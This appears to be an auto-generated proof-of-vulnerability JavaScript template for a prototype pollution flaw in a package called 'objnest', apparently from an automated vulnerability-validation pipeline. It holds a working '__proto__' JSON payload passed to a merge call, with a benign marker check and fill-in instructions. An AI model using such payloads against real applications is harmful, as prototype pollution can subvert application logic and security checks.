// Auto-generated PoV skeleton for objnest_5.0.0 (CWE-1321)
// Package: objnest
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key '__proto__'
const target = require('objnest');

// _payload is pre-built for the '__proto__' attack vector.
// JSON.parse forces __proto__ to stay as an own property
const _target = {};
const _payload = JSON.parse('{"__proto__": {"_dt_003ae0d3": true}}') ;

// {{TRIGGER_CALL}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['_dt_003ae0d3'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {
  const nested = target();
  nested.merge(_target, _payload);
} catch (e) {}

if (({})._dt_003ae0d3 === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}